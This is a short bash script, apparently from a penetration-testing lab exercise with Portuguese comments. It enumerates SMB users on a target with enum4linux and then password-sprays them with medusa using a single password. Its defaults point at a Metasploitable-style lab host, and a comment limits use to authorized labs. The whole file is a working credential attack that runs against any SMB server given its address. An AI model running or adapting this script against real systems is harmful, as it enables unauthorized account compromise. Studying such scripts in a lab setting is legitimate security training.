#!/usr/bin/env bash
#
# 03_spraying_smb.sh — Enumeracao de usuarios + Password Spraying em SMB
# Uso: ./03_spraying_smb.sh <IP_DO_ALVO> <SENHA_UNICA>
# Exemplo: ./03_spraying_smb.sh 192.168.56.102 msfadmin
#
# AVISO: Use apenas em ambiente de laboratorio autorizado.

set -euo pipefail

ALVO="${1:-192.168.56.102}"
SENHA="${2:-msfadmin}"
USUARIOS="../wordlists/usuarios.txt"
SAIDA="../images/resultado_smb.txt"

echo "[*] Etapa 1: Enumerando usuarios SMB em ${ALVO}..."
enum4linux -U "${ALVO}" | tee ../images/enum_usuarios.txt || true

echo "[*] Etapa 2: Password spraying (senha unica: '${SENHA}') contra a lista de usuarios..."
medusa -h "${ALVO}" \
       -U "${USUARIOS}" \
       -p "${SENHA}" \
       -M smbnt \
       -t 1 \
       -O "${SAIDA}"

echo "[+] Concluido. Resultado salvo em ${SAIDA}"
